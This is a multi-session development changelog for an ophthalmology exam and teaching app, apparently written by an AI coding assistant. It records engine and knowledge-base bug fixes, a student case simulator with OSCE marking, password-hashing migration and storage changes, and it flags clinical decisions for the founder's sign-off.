  automatically on next sign-in — verified in a browser: plaintext count went
  1 → 0 and the old password no longer appears in the store.
  **Still honest:** this is not authentication. Anyone with the device can
  bypass the sign-in screen. What it buys is that a leaked store no longer
  reveals a password. The Admin panel now shows the plaintext count.
- **Signing out landed you on the wrong form.** After creating an account, the
  sign-in fields stayed hidden and logout dropped you on "Create new account".
  `doLogout()` now restores the sign-in view and clears the fields.
- **Two KB loaders had drifted.** `tools/lib/load-kb.js` was missing three
  knowledge files that `load-engine.js` loads, so half the suite reasoned about
  a differently-assembled knowledge base. Aligned, with a test that fails if
  they diverge again.
- **A NUL byte in `js/auth-crypto.js`** made grep treat it as binary. Fixed,
  and the audit now fails on any NUL byte in source.
- **`ARCHITECTURE.md` claimed 130 conditions; the build has 394** — every count
  was ~3× stale, and it still listed "ICD codes never populated" as open when
  all 394 now carry one. Corrected, and the audit fails if it drifts again.

The audit also had to be made honest about itself: its first run produced 12
false wiring failures by matching `.replace(`, `JSON.stringify(` and `if (`,
and flagged `js/claude.js` for privacy because of a **comment** saying PII must
never be sent. Both fixed — an audit that cries wolf teaches people to ignore it.

### Packaging
`START-HERE.md` plus a zip of the whole build. Verified by unpacking it
somewhere else and running `npm test` (343/343) and the audit (0 FAIL) from
the extracted copy.

**Verification:** suite **343/343** (12 new). Browser-verified: signup stores no
plaintext, wrong passwords rejected, legacy migration works, sidebar groups fold
and persist, active step forces its group open, and age tokens fire correctly at
8 / 25 / 55. No console errors.

---

## 2026-07-26 — Session 11r: Stress test, integrity fixes, and the simulator starts showing values

### Stress test — what an adversarial pass found
Not a feature session. I attacked the teaching layer instead of describing it,
and it did not survive contact.

- **Domain was empty for 137 of 394 conditions.** The nine curated KB files
  carry their domain as the loader's registry key, never as a property; only
  the expansion batch carried `domain` inline. So everything reading
  `cond.domain` bucketed 35% of the KB as "Other" — including dry eye, every
  conjunctivitis, blepharitis, stye, chalazion, pterygium. That silently broke
  domain-scoped assignments, the "your weakest area" recommendation, OSCE
  station labels and analytics-by-domain. Picking "Surface & Lids" returned 42
  of the 72 that belong to it. **Fixed in the loader**, so every reader — and
  every future one — is corrected at once. The Other bucket is now empty.
- **A "Glaucoma block, 20 cases" served 5 cases from other domains and marked
  the student complete.** `assignNextCase()` fell through to a whole-KB random
  pick once the domain ran dry, so the record asserted something untrue about
  what was practised. It now repeats within the domain, and `assignPoolSize()`
  clamps the target to what a scope can actually supply.
- **The engine ignored a pure astigmat's refraction entirely.** The whole
  refraction block was gated on `V.rx.od_sph`, so "plano / -2.50 x 90" produced
  no astigmatism token and skipped the anisometropia check. Gate widened to any
  refraction value; no threshold changed.

### The simulator was handing students the answer
Measured across all 394 conditions: with a case fully examined, **the truth
ranked 1st or 2nd every single time — 132 of 132, never absent.** It cannot be
otherwise, because cases were built from the same tokens the engine ranks with.
A simulator whose engine is never wrong teaches automation bias, which is the
opposite of what an advisory-only product exists to teach.

Worse, `simExamine` pushed the TOKEN onto the record: a student clicked Examine
on IOP and was told **"high IOP"** — the conclusion, not the measurement. The
interpretive step is the skill, and it was being skipped.

### First fix: simulated patients now present like patients
New `js/simulation-presentation.js` runs the engine backwards. Given a finding
a case carries, it writes onto the chart what a clinician would actually have
recorded, and lets the **engine derive the token from it** exactly as in a live
exam. Three routes, all of them already the app's own vocabulary:
**symptom chip** (SYM_CATS) · **finding label** (FINDING_TOKEN_MAP) ·
**measured value** (a number satisfying the engine's own published rule).

A student now sees:

> *Patient aged 42 — halos around lights · IOP 25 / 25 mmHg (GAT) ·
> subjective +1.59 / +2.83 DS · van Herick grade 2 both eyes*

instead of `high_iop, narrow_angle, halos, hyperopia`.

**The anti-fabrication guarantee is a round-trip test.** Every measured rule
cites the engine rule it inverts, and `tests/simulation-presentation.test.js`
applies the rule to a blank visit, runs the **real engine**, and requires the
token back — 25 draws per rule, since values come from a band rather than a
fixed number (so nobody learns "34 mmHg means angle closure"). A rule that does
not round-trip is a fabricated number and fails the build. Two did, and both
turned out to be real bugs: the astigmatism gate above, and a contact-lens rule
writing the wrong field.

Also fixed while wiring it:
- **Procedure names were being revealed as findings.** The KB's `tests` arrays
  mix real results (`RNFL_thinning`) with the name of the procedure
  (`lid_position_exam`, `blink_exam`, `clinical_exam`). Cases now only contain
  findings that can actually be put on a chart; `req` is never filtered.
- **Measured findings were routed by symptom, not by test.** TBUT and Schirmer
  landed under Chief Complaint, making dry-eye cases answerable from one
  screen. Each rule now declares its own step. Cases spanning 3+ sections rose
  from 100 to 144; single-section cases fell from 92 to 66.
- **One measurement, written twice.** Van Herick and C:D were each written by
  two tokens, the second overwriting numbers the student had already been
  shown. Rules now declare what they subsume.

⚠ **For the founder:** the KB's `young_age` means *under 18* (the engine's
rule), and several conditions use it where *young adult* looks intended — the
simulator was generating optic neuritis in a five-year-old. It now draws from
the upper part of the bracket as a stopgap, changing no clinical claim.
**Whether `young_age` should be split into paediatric vs young-adult is a
clinical decision and is yours.**

**Verification:** suite **318/318** (14 new).

### Second fix: the engine can now be wrong in front of a student
New `js/simulation-realism.js`. Cases stop being textbooks and start behaving
like patients, three ways:

- **Incomplete** (99% of conditions) — supporting features missing, as patients
  usually are. Defining findings are never dropped.
- **Two problems** (96%) — a second, genuinely separate condition, chosen from
  a different domain, never urgent, non-contradictory in both directions.
  **Either diagnosis is accepted**, because marking a student wrong for
  spotting the second problem teaches them not to look. This is the product's
  own multiple-independent-problems idea used for teaching.
- **Engine misled** (27%) — the copilot's top answer is deliberately not the
  truth. This is the case the whole rebuild exists for.

Tiers decide what a student meets: **Guided is textbook only** (learn the
pattern first); **Challenge never shows a textbook case**.

**Why this is safe.** Nothing is invented: every finding added or removed
already belongs to a real KB condition, and a confuser must **already share
≥2 findings with the truth** in the KB. Every candidate case is then **run
through the real engine and discarded if it does not behave as claimed** — a
case is not shown on the hope that it misleads, it is shown because it was
verified to. Fenced by 12 tests.

**Two hard rules on the discordant cases:**
1. **A red flag is never muted.** Misleading the ranking is allowed;
   suppressing an urgent alert is not. A discordant case built on an urgent
   condition is only accepted if the engine still raises its alert — which
   makes the strongest point in the product: *the ranking was wrong and the
   safety alert was still there, which is exactly why alerts are never ranked.*
2. **There must be something that separates them, and the student must have
   been shown it.** Without a discriminator on the chart the case is unfair,
   not hard. This rule cut discordant buildability from 38% to 27% and was
   worth it.

The debrief now names the miss: *"It ranked Angular Blepharitis first. The case
was Viral Conjunctivitis. What pulled it: lateral canthus irritation, burning,
cracking skin — findings this patient genuinely had, which Angular Blepharitis
also produces. What should have held you: watery discharge — required by Viral
Conjunctivitis, and not by Angular Blepharitis."*

### Third fix: the score stopped rewarding anchoring
`efficiency` is **removed**. It measured productive sections against sections
opened, which gave a **complete systematic examination 16%** and
knowing-where-to-look **100%** — it scored anchoring and premature closure, the
two commonest serious diagnostic errors, as skill. Examining a section that
turns out normal is a negative finding, not waste.

Replaced by **Evidence** — did you have every defining finding when you
committed — plus an explicit **premature-closure** callout when a student is
right on incomplete evidence: *"On this patient it worked; on the next one it
is how a diagnosis gets missed."* Thoroughness is reported as a plain fact, not
scored. The OSCE **gathering** mark had the same flaw and was corrected the
same way. XP now rewards committing with the evidence and working a
non-textbook case, rather than speed.

**Verification:** suite **331/331** (13 more). Browser-verified end to end with
no console errors: values landing on the chart (IOP 23/23 in the real field,
`high_iop` never handed over), a discordant case worked to a debrief that names
what misled the engine, premature closure flagged, and a comorbid case
accepting the second diagnosis. Screenshots 50–54.

---

## 2026-07-26 — Session 11q: Laterality confirmed, modules interconnected, simulation → a real teaching system

### 1. Chart laterality — confirmed and documented
Founder asked me to confirm it. Web search was unavailable (monthly spend cap),
so it was settled from anatomy and the reasoning written into the constant:
the disc sits **nasal** to the fovea; a fundus chart is drawn as the examiner
views it, un-mirrored; facing the patient, their **right** eye is on the
examiner's **left**, so the nose — and with it the nasal retina and the disc —
falls to the examiner's **right**. Cross-checked against the macula being
temporal. `DRAW_DISC_SIDE_OD` changed `"left"` → `"right"`.

### 2. Optional modules are now wired into the rest of the build
They were standalone forms. Now:
- **Into the engine** (`js/engine.js` SOURCE 11) — a white red reflex emits
  `leukocoria`, a manifest squint emits `manifest_squint`, suspected amblyopia
  emits `reduced_vision`, poor contact-lens comfort emits
  `contact_lens_intolerance`. Verified: white red reflex fires the urgent
  leukocoria alert and yields congenital cataract / retinoblastoma / Coats;
  a normal red reflex yields nothing. No new clinical claims — every token
  already existed in the registry.
- **Across sections** (`js/module-links.js`) — each module shows a read-only
  "already recorded" strip of the relevant core findings with an edit-jump, so
  the same value is never asked twice, and contact lens pulls the habitual Rx
  straight from Refraction.
- **Into the report** — module findings appear in their own report sections.

### 3. Simulation rebuilt as a progression system, not a one-off drill
The product question was *"why would a student open this again tomorrow?"*
Three answers, each in its own inspectable file:
- **Difficulty that teaches** (`js/simulation-progress.js`). Four tiers, and
  the lever is not case difficulty — it is **switching the copilot off**.
  Guided (differentials + next-test hints) → Standard (engine, no hints) →
  Challenge (**engine hidden**, no shortlist, search the whole KB) → OSCE.
  The advisory panel, the reasoning map and the header confidence badge all
  obey the same gate, so nothing leaks the answer; committing reveals the
  engine again so the student can compare it against their own reasoning.
  The gate is driven by `simEngineHidden()`, which is false whenever a
  simulation is not running — **a real exam can never lose its advisory panel**,
  and a test locks that.
- **Honest scoring.** Examining every section used to be free. Now **accuracy,
  efficiency and calibration are scored and shown separately**, so a student
  sees *which* skill is weak: efficiency penalises brute-forcing (productive
  sections ÷ sections with findings, times productive ÷ total opened), and
  calibration compares stated confidence — asked **before** the reveal — with
  the outcome, calling out confident-and-wrong as over-confident.
- **A reason to explore.** Recommendations point at the conditions they got
  wrong, domains never touched, their weakest domain, and stepping up a tier —
  each with the reason shown. Plus XP weighted toward the harder tiers, levels,
  mastery (repeat success, not one lucky guess) and a daily streak.

### 4. OSCE circuit (`js/osce.js`, `js/osce-ui.js`)
Built as an actual circuit, not a harder quiz: fixed station time with a bell
that **closes the station whether or not you are finished** (recorded, not
forgiven), engine hidden throughout, no going back, and **marks withheld until
the circuit ends** so station 1's feedback cannot coach station 2.
The marking schedule scores four domains **separately** — data gathering,
finding the decisive sign, the diagnosis, and **safety** — so a student can
pass on diagnosis and still be told they missed the red flag. Safety is only
assessed on stations that actually carry an urgent finding.
⚠ **NEEDS_CLINICAL_REVIEW** — station time (5 min), weights (25/25/35/15) and
the pass mark (60%) are engineering teaching defaults, **not** a published
examination standard. All in `OSCE_CONFIG` for the founder to set. Every screen
says it is practice and certifies nothing.

### 5. Assignments (`js/assignments.js`, `js/assignments-ui.js`)
Faculty set work from the Teaching tab: title, format (cases or OSCE),
difficulty, scope (common / anything / red flags / one domain), how many, due
date, note, and either named students or the whole cohort. Cases are generated
**at launch time from the KB**, so an assignment is a small rule that never
goes stale rather than a frozen list of questions.
Completion counts **distinct conditions**, so repeating one case does not
finish the work; the next case served is one the student has not done. Students
see assigned work on Study with live progress and stay inside the assignment
between cases. Faculty see per-student cohort progress. A station closed by the
bell is credited exactly like one the student finished.
Learning telemetry only — namespaced per user, kept out of patient storage, and
a test asserts one student's progress cannot leak into another's.

### Fixed along the way
- The simulation banner and the "copilot off" panel stayed on screen behind the
  debrief after a session ended — `simEnd()` now repaints.
- Free practice no longer gets silently credited to an assignment the student
  was working on earlier.
- "End" inside a circuit now marks the stations already completed instead of
  discarding them.
- The Study "Suggested next → Go" button launched a freshly re-rolled
  suggestion rather than the one shown; recommendations are now cached.

**Verification:** suite **304/304** (23 new in `tests/simulation-osce.test.js`
covering anti-fabrication, the engine gate, efficiency/calibration/XP, OSCE
marking and assignment progress). Browser-verified end to end with no console
errors: engine hidden at Challenge without leaking a differential, full OSCE
circuit through station break to circuit debrief, assignment created by faculty
→ visible to the student → cohort progress, and all three modules plus the
clinic packs rendering. Screenshots 30–49.

**Divergence from ARCHITECTURE.md:** none — the doc does not yet cover the
teaching layer. Updated there.

---

## 2026-07-25 — Session 11p: Evidence gate, sourced colour guide, clinic packs, simulation

### 1. Engine — context can no longer create a differential ⚠ safety
Founder: *"just entering age should not relate to a disease being fired."*
**Reproduced:** age 6 and nothing else put **Retinoblastoma** in the
differential — matched on `young_age`, with its required `leukocoria` still
**missing**. The existing hard rule only demanded ≥1 `req` token match, and
`young_age` satisfied it.
**Fixed** with `CONTEXT_ONLY_TOKENS` — demographics and background risk
(family history, diabetes/hypertension/thyroid/autoimmune/RA/SLE/MS/migraine/
eczema, blepharitis, contact-lens wear, trauma, steroid, stress, recent viral).
A condition now needs ≥1 **substantive** match across req+sup+tests, or it
scores 0. Context still *sharpens* a differential real findings raised; it can
no longer create one.
**And what an age SHOULD do** — a child now prompts *documentation*: add the
Paediatric section (birth history, fixation, squint, amblyopia), assess
binocular status, consider cycloplegic refraction ≤8. Suggestions, never a
diagnosis. `tests/evidence-gate.test.js` locks all of it; red flags unaffected.

### 2. Drawing — colour guide compiled from sources, and a toggleable guide
The colour code is now compiled and cross-checked from **six published teaching
sources** (linked in-app) in `js/drawing-guide.js`, each entry marked
**agreed** or **varies** so firm convention is distinguishable from local
practice. It covers both charts plus the composite rules the sources teach:
a retinal break is **outlined blue, filled red**; detachment shaded blue
against red attached retina; **all** pre-retinal/media lesions green; cornea
drawn **frontal + cross-section**; record lesion size in mm; scar (black
outline) drawn differently from active infiltrate (yellow).
Toggled by a **Guide** button in the drawing toolbar. The palette *is* the
guide, so swatches and documentation can never drift apart.

### 3. Anterior segment documentation templates (were missing)
A template selector now offers: anterior segment frontal · **cornea frontal +
cross-section** (epithelium/stroma/endothelium guides, size prompt) ·
**corneal ulcer / infiltrate chart** (measurement grid + prompts for infiltrate
and defect size, depth, hypopyon, vessels, thinning, perforation) · **lids &
adnexa** (MRD1/MRD2, aperture, levator function, lid position, lagophthalmos) ·
**gonioscopy** in four quadrants.

### 4. Specialty clinic packs (8) + the missing test areas
Clinic packs cluster extra sections for a kind of session — **Dry Eye,
Refractive Surgery, Myopia, Oculoplasty, Ocular Prosthesis, Sports Vision,
Operation Theatre, Screening/Camp** (community, school, workplace, diabetic,
quick triage) — **185 fields**. The core 22-step flow is untouched (22 default,
sections appear/disappear with the pack).
This closes the called-out gaps: **keratometry** now appears where it is used
(refractive surgery, myopia, contact lens), and **LASIK / PRK / SMILE /
enhancement** get a full pre-op→post-op record (stability, CL holiday,
topography + ectasia indices, pachymetry, scotopic pupil, WTW, ACD,
endothelium, flap/ablation, residual stromal bed, haze, counselling).
Packs are pure **data** rendered by one generic renderer — a new clinic is a
data edit, not new UI code.
Also: role renamed **"Technician / Investigations" → "Investigation unit"**.

### 5. Clinical simulation for students (new)
The quiz asks *"what is this?"*. Simulation asks **"how would you find out?"** —
the student works a virtual patient through the real 22-step interface with
every finding **hidden until they examine that section**. The live engine sees
only what has been revealed, so the differential visibly narrows as they work.
- Cases are **derived from the knowledge base**, never invented — ground truth
  is the condition's own req/sup/**tests** tokens, so a case can contain no
  clinical claim the KB does not already make, and inherits its review status.
- Objective signs spread a case across the exam (angle closure → chief
  complaint, IOP, gonioscopy, slit lamp), so the student must actually work
  the examination rather than read a symptom list.
- Debrief reports: sections examined, **defining findings uncovered vs missed**,
  sections with findings never examined, what the engine had on their evidence,
  time taken, and the About note.
- Simulated patients are flagged and excluded from real records, analytics and
  export, exactly like practice records.
- Launcher on the student's Study tab: common / any / urgent-red-flag scope.

**Verification:** suite **281/281**; browser-verified throughout (age-gate
behaviour, guide + all five anterior templates, all clinic packs toggling and
persisting, and a full simulation run from launch to debrief). No console errors.

---

## 2026-07-25 — Session 11o: Drawing upgrade, full BV evaluation, three new sections

### Drawing — colour-coded charts and real tools
Was a plain grey circle with a pen and six unlabelled colours; saved drawings
were **never displayed anywhere**. Now:
- The conventional ophthalmic **colour code**, every swatch labelled with what
  it marks, the selected colour's meaning shown live, and the whole key
  **saved with the drawing** so the meaning travels into the record.
- Proper templates: fundus is a **concentric chart** (posterior pole / equator
  / ora serrata) with **12 clock hours**, radial spokes, disc + macula, N/T
  labels — the layout used to chart breaks and detachments. Anterior segment
  gets limbus / iris / pupil, a locating grid and clock hours.
- Tools: pen, straight line, ellipse with live preview, **hatch** (for lattice /
  thinning), eraser, **undo + redo**, and per-eye OD/OS charts. Canvas 500² → 760×560.
- Saved drawings render as a gallery on the slit-lamp and fundus pages,
  clickable to open full size with the colour key, and deletable.
- ⚠ Colour meanings vary by school/region and chart laterality is a single
  constant (`DRAW_DISC_SIDE_OD`) — **founder to confirm**.

### Binocular vision — full evaluation
From ~10 fields to a complete orthoptic work-up in five collapsible sections
(**72 fields**): alignment (cover test with deviation type + laterality,
comitancy, Hirschberg, Krimsky, Maddox, von Graefe H+V dist+near, modified
Thorington, 4Δ BO, Park's 3-step, nine-positions), sensory fusion (Worth 4-dot
with structured outcomes, Bagolini, stereo + test used, suppression, NRC/ARC,
visuoscopy fixation), vergence (NPC + target, full BI/BO ranges, vergence
facility + failing direction, fixation disparity, associated phoria, AC/A
calculated + gradient, CA/C), accommodation (amplitude OD/OS/OU + method,
monocular + binocular facility + failing lens, NRA/PRA, MEM/Nott lag), and
analysis (Sheard's / Percival's, impression, management).
Engine-facing field names unchanged. **No new norms invented** — only the
values already stored in `MORGANS` / `hofstetter()` are shown.

### Three new sections, as optional modules
Paediatric, Low Vision and Contact Lens were "almost negligible". Built as
**optional modules** so the **core 22-step flow is unchanged** for a routine
adult exam — switch one on from Demographics and its section appears in the
sidebar (verified: 22 steps by default, 25 with all three on, and the step
disappears again when switched off).
- **Paediatric**: birth/developmental history, fix-and-follow + CSM per eye,
  objection to occlusion, preferential-looking acuity, red reflex (leukocoria
  recorded as a finding), cycloplegia, squint type/onset/constancy, amblyopia
  type/density/occlusion history/compliance, referral source.
- **Low Vision**: patient's own goals first, distance+near VA, near chart and
  working distance, contrast, reading speed, functional field, glare/lighting/
  tint, magnification that worked and how it was arrived at, aids trialled and
  outcome, eccentric viewing, training, mobility, registration and support
  referral, driving.
- **Contact Lens**: indication, wearing history, K readings / HVID / TBUT,
  lens type/material/modality, full OD+OS parameter table (BC, dia, power, cyl,
  axis, add), centration, movement, fluorescein pattern, over-refraction, VA,
  comfort, handling taught, care system, hygiene advice, aftercare interval,
  complications.

### Investigations
- Role renamed **"Technician / Investigations" → "Investigation unit"**.
- Catalogue broadened **26 → 45 tests across 12 categories**: gonioscopy/angle
  imaging, diurnal IOP phasing, corneal hysteresis, ultra-widefield, fundus
  autofluorescence, microperimetry, dark adaptometry, meibography/interferometry,
  confocal microscopy, corneal scrape + microbiology, exophthalmometry, lacrimal
  syringing, dacryocystography/scintigraphy, cycloplegic refraction, axial-length
  myopia monitoring, preferential-looking acuity, contact lens fit assessment,
  keratometry, low-vision assessment.

⚠ All of the above records **fields and descriptive categories only** — no
thresholds, normal ranges, eligibility criteria or interpretation. Magnification,
amblyopia management, lens selection and registration remain clinical decisions.
Nothing in these modules is fed to the diagnostic engine.

**Verification:** suite **275/275**; browser-verified drawing (template, colours,
shapes, undo/redo, save + gallery), module on/off with step counts, each module
page rendering and persisting data, and the BV page at 72 fields. No console errors.

---

## 2026-07-25 — Session 11n: Refraction rebuild, colour vision, file storage, investigation hand-off

Founder review of the clinical depth of the build. Four of the eight items he
raised are done and shipped; the rest are listed at the end as still open.

### 1. Refraction — rebuilt to the real clinical sequence
Staged: **current correction → objective → subjective → final Rx**.
- Habitual: spectacles or CL, powers + VA through them, CL base curve /
  diameter / modality / material, age of the current Rx.
- Objective: structured autorefractor, and retinoscopy with a **Dry /
  Cycloplegic** state and working distance. Choosing Cycloplegic opens an
  agent / drops / instilled-at / hold block with a live **"holding — X of N min"**
  timer and a *separate* post-cycloplegic table, so the wait is explicit and
  wet values never overwrite dry ones.
- Subjective (engine-facing; `od_sph` etc. deliberately unchanged) with BCVA
  and binocular balance. Final prescription with lens type and wearing advice.
- Copy-forward buttons move powers between stages; only non-empty values move,
  so a copy never blanks existing work.
- VA page gained pinhole interpretation + a remarks field.
- Spectacle advisor now reads the **issued** Rx (final if written, else subjective).

### 2. Colour vision — and a real engine bug fixed
The engine fired `color_vision_loss` for **any** value other than the literal
string `"14/14"` — so a normal `17/17`, or the word `Normal`, was scored as a
defect — and `color_os` was **never read at all**. 15 KB conditions consume that
token, so false positives quietly inflated optic-neuropathy differentials.
Now: explicit one-tap result (Normal / Defective / Not tested), then detail
(test used, plates, per-eye scores, nature, axis, severity, D-15). A defect
marked **known congenital** is documented but not scored as acquired disease.
Legacy free text is parsed as a fraction and understands the usual words.
`tests/colour-vision.test.js` locks both directions.

### 3. File storage — IndexedDB + compression
Attachments were base64 data URLs in localStorage (~5 MB for the whole app), so
files over ~1.5 MB were **rejected outright**. Now blobs go to **IndexedDB**
(hundreds of MB) with only a small record + thumbnail kept inline, and images
are downscaled/re-encoded with three clinician-selectable profiles. Measured on
an 8.77 MB photo: Diagnostic 1.1 MB (−87.5%), Standard 439 KB (−95.1%), Compact
156 KB (−98.3%). Compression is lossy and the UI says so; PDFs are never
re-encoded; a "compressed" result is discarded if it is not actually smaller.
`fsCloudUpload()` copies to the user's **own** Supabase Storage bucket — a no-op
unless they connected their own project.

### 4. Investigation ordering, hand-off and review (new)
The missing multi-person workflow, now built end-to-end:
clinician **orders** (with urgency + clinical question) → order appears in a
shared **Investigations queue** → a **technician / other clinician** opens it,
records structured values, uploads the report, marks it done → the ordering
clinician sees **"results ready"**, reviews and **signs off**.
- Orders live on the *patient* so they survive the hand-off, but carry the visit
  they were raised from.
- New **Technician / Investigations** role with the queue as its landing tab;
  Investigations tab added for clinicians.
- A 26-test catalogue supplies both the order picker and the structured result
  fields, covering the gaps called out: **A-scan biometry** (AL/K1/K2/ACD/LT/
  formula/IOL/target), **B-scan**, **UBM**, **visual field analysis** (strategy,
  MD/PSD/VFI, GHT, reliability indices, pattern), **contrast sensitivity**
  (Pelli-Robson / CSV-1000 / Mars), **ROP screening** (ICROP zone / stage /
  extent / plus / A-ROP with GA, birth weight, PMA), electrophysiology
  (ERG / mfERG / PERG, VEP, EOG), specular microscopy, tear-film work-up,
  topography, orthoptic assessment, bloods and neuroimaging.
- ⚠ The catalogue records **fields and internationally-used descriptive
  categories only** — no thresholds, normal ranges or interpretation. Nothing
  in it diagnoses. Flagged `NEEDS_CLINICAL_REVIEW` for founder sign-off.

**Verification:** suite **275/275**. Browser-verified end-to-end: staged
refraction copy chain + cycloplegic timer; colour-vision scoring in both
directions; 8.77 MB image compressed and read back out of IndexedDB; and the
full order → perform → upload → review → sign-off hand-off across two different
signed-in users with no console errors.

### 5. Certificates
Five **modifiable** templates (colour vision, low vision / visual impairment,
visual fitness, spectacle prescription, contact-lens specification), each
pre-filled from the exam as editable label/value rows with an editable
statement and signature block, printed without app chrome and audit-logged.
⚠ **No eligibility thresholds or pass/fail logic** are encoded — those vary by
country, employer and licensing authority. Entopic formats the document and
fills in the measured findings; the opinion and signature are the clinician's.

### Still open from this review (not yet built)
- **Low-vision, paediatric, binocular-vision and contact-lens sections.** The
  `bv` data model is already reasonably complete (cover test, NPC, vergence
  ranges, AC/A, accommodation, MAF/BAF, NRA/PRA, stereo, Worth 4-dot) but the
  UI is thin; low vision, paediatric and contact lens have no dedicated section
  at all beyond what the refraction rebuild added (habitual CL parameters).
- **Anterior/posterior segment drawing upgrade** (colour-coded, standard
  ophthalmic notation) — flagged by the founder as important for documentation.

---

## 2026-07-25 — Session 11m: Whole-build UI/UX wiring audit + refinements

**Founder asked: is everything connected and wired? Then refine the UX.**

**Audit (objective, over the real source):**
- **No dead buttons.** All 105 inline event handlers across every JS + HTML file
  resolve to a defined function. Now enforced permanently by
  `tests/ui-wiring.test.js`.
- **All 8 modals** have working close buttons; **all 22 exam steps** render real
  pages (no "under development" fallback); the **mobile engine drawer**
  (`toggleEngineView` → `body.engine-open`) works at ≤1000px.
- **Found 5 built-but-ORPHANED features** — real, working panels with NO entry
  point a user could reach: `renderSpectacleAdvisor`, `renderOSDI` /
  `renderSmartIntake`, `renderRiskCalculators`, `renderMedicationReview`.

**Refinements this pass (the clinically-safe wirings):**
- **Spectacle Lens Guidance** wired into the **Refraction** step — standard
  optical practice (lens index/material, design, coatings) derived from the
  entered Rx; self-gates until an Rx is present. Verified rendering with a real
  Rx.
- **Dry-Eye Score (OSDI)** wired into **Chief Complaint** as a collapsed-by-
  default optional tool with a running score badge. OSDI is a validated public
  instrument (Schiffman 2000); scoring is the standard `sum × 25 / answered`
  with the published severity bands. Screening only — it never auto-adds tokens
  (the clinician decides). Verified: 3 answers → 58.3 "Severe", correct formula.
- New guard test asserts these stay reachable so they can't silently orphan again.

**Deliberately NOT wired — flagged for founder's decision** (guardrails: no
unverified clinical stats, product-placement is the founder's call):
- `renderRiskCalculators` (OHTS 5-yr conversion %, ETDRS DR grading) and
  `renderMedicationReview` (drug ocular-effect claims) emit specific clinical
  figures from a "simplified" model I can't verify against the published
  sources — surfacing them unverified would breach the no-fabricated-stats
  guardrail. They need his clinical sign-off (or a cited source) first.
- `renderSmartIntake` overlaps the existing rich chief-complaint chips — likely
  redundant; left for a product call on whether it's a distinct quick-entry mode.

**Verification:** full suite **268/268** (266 + 2 UI-wiring guards); no page
errors at 1440 / 820 / 400 px; offline path and red flags untouched (this is
presentation + wiring only, no engine/KB logic changed).

---

## 2026-07-25 — Session 11l: Token synonym integrity — one concept, one token

**Founder caught a real integrity risk.** He noticed `high_iop` and
`IOP_very_high` looked like "the same thing mapped differently" and suspected
more cases that would fragment the diagnostic engine. He was right that the
class of bug exists — though the specific pair he saw turned out to be fine.

**Findings:**
- **`high_iop` vs `IOP_very_high` is NOT a duplicate** — they're graded tiers
  (`high_iop` > 21, `very_high_iop` > 30) and BOTH fire above 30, so a condition
  keyed on the milder token still matches at very high pressure. Cumulative, not
  competing. But the *name* `IOP_very_high` broke the `high_iop`/`normal_iop`
  convention, which is exactly what made it look like a bug — renamed to
  `very_high_iop`.
- **Real synonym-splits found and fixed** — clinically identical inputs that
  produced DIFFERENT tokens, so the differential depended on which phrasing the
  clinician happened to click:
  - "Watery eyes" / "Excess tearing" / "Overflowing tears" → three tokens
    (`watering` / `tearing` / `excess_tearing`) → now all `watering`.
  - "Blurred near vision" / "Difficulty focusing near" (`near_blur` / `blur_near`)
    → now `near_blur`.
  - "Difficulty reading" / "Trouble reading" (`difficulty_reading` /
    `reading_difficulty`) → now `difficulty_reading`.
  - "Reduced overall vision" / "General vision loss" (`reduced_vision` /
    `vision_loss`) → now `reduced_vision`.

**The fix (bounded, one mechanism):** a single `TOKEN_ALIASES` map in
`js/data-model.js` is the source of truth. The engine's `addToken` canonicalises
EVERY producer through it — chips, free-text, findings, derived measurements —
so synonyms converge on one token; the KB (all 10 domain files) was migrated to
the canonical tokens; the registry generator applies the same map. All chips are
kept (no UI removed) — they just converge internally.

**Safety net added** (`tests/token-synonyms.test.js`): fails if any alias token
is ever consumed by the KB, if the alias map has chains/self-maps, or if a NEW
word-order/plural synonym pair appears in the matching vocabulary un-aliased —
so the next "high_iop vs IOP_high" is caught before it ships.

**Verification:** registry 564→559 tokens; full suite **266/266** (263 + 3 new
guards) including golden vignettes and the un-suppressible red flags. Confirmed
all three tearing chips now emit `watering`, and IOP 35 still yields both
`high_iop` + `very_high_iop`.

**Flagged for founder's clinical call:** consolidating vision-loss surfaced a
genuine near-tie — **Optic Neuritis vs Stargardt / Cone Dystrophy** for painless
central/colour vision loss in a young patient (they legitimately share
reduced_vision, colour-vision loss, central scotoma, reduced contrast). Left as
a real differential; you may want to sharpen it with a discriminator (RAPD /
family history). Also: a broader chip-vocabulary review found a few *possible*
(nuanced) synonym clusters I did NOT auto-merge — asthenopia/eye_strain/fatigue,
head_tilt/abnormal_head_posture — left for your judgement.

---

## 2026-07-24 — Session 11k (cont.): Portable core schema + backend recommendation

**Fixed a real gap in "set up your own backend".** `BACKEND_OWNERSHIP.md` told
the founder to run `001` then `002`, but **`001` never existed as a file** — the
core schema (clinics, patients, visits, encounters, KB tables, RLS, the private
membership helpers) had only ever been applied directly to the not-founder-owned
project via tooling. So the founder literally could not reproduce the full
backend on a project they own. Now fixed:

- **`db/migrations/001_core_schema.sql`** — the complete core schema, reconstructed
  faithfully by introspecting the reference project's live structure (tables,
  columns, constraints, RLS policies, `private.*` SECURITY DEFINER helpers,
  indexes, realtime). Idempotent.
- **Verified by actually running it:** spun up a throwaway PostgreSQL 16, stubbed
  the Supabase `auth` schema, and applied `001` → `002` on a fresh database. Both
  apply cleanly and are **re-runnable without error**; the result reproduces the
  reference exactly — **9 tables, 20 RLS policies, 7 functions**.
- **Bug found + fixed in `002` while testing:** its `profiles_insert_own` policy
  was preceded by a `drop policy if exists "profiles_upsert_own"` (wrong name),
  so a second apply errored. Corrected the drop to match — `002` is now
  idempotent too. (No effect on any live DB; first-apply was always fine.)

**`docs/BACKEND_RECOMMENDATION.md`** — the plain-language decision doc the founder
asked for: bottom-line recommendation (**Supabase, own account**; free to start,
~$25/mo Pro when real patient data arrives), an honest comparison vs Firebase /
custom server / raw cloud, real cost numbers, a **compliance flag** (HIPAA/GDPR
BAA needed before real PHI goes cloud-side — a founder spend/legal decision), a
scaling roadmap, and the exact **~15-minute step list the founder does from their
side** (create project → copy URL+anon key → run 001+002 in the SQL editor →
Connect in-app → two-device test). Reaffirms I won't spend their money or send
data to a backend they don't own.

**Guardrail note:** no diagnostic logic in the database; PII (`patients`) stays
separate from de-identified analytics (`encounters`); backend remains OFF by
default and never a runtime dependency for an exam.

---

## 2026-07-24 — Session 11k: KB batch 19 + onset tokens now feed the engine properly

**KB batch 19 — 2 genuinely-missing conditions** (both ICD validated real +
billable via the ICD-10 MCP, both `NEEDS_CLINICAL_REVIEW`): Facial Nerve Palsy
(Bell's) — Ocular (**G51.0**), Ophthalmoplegic Migraine (**G43.B0**). Each ships
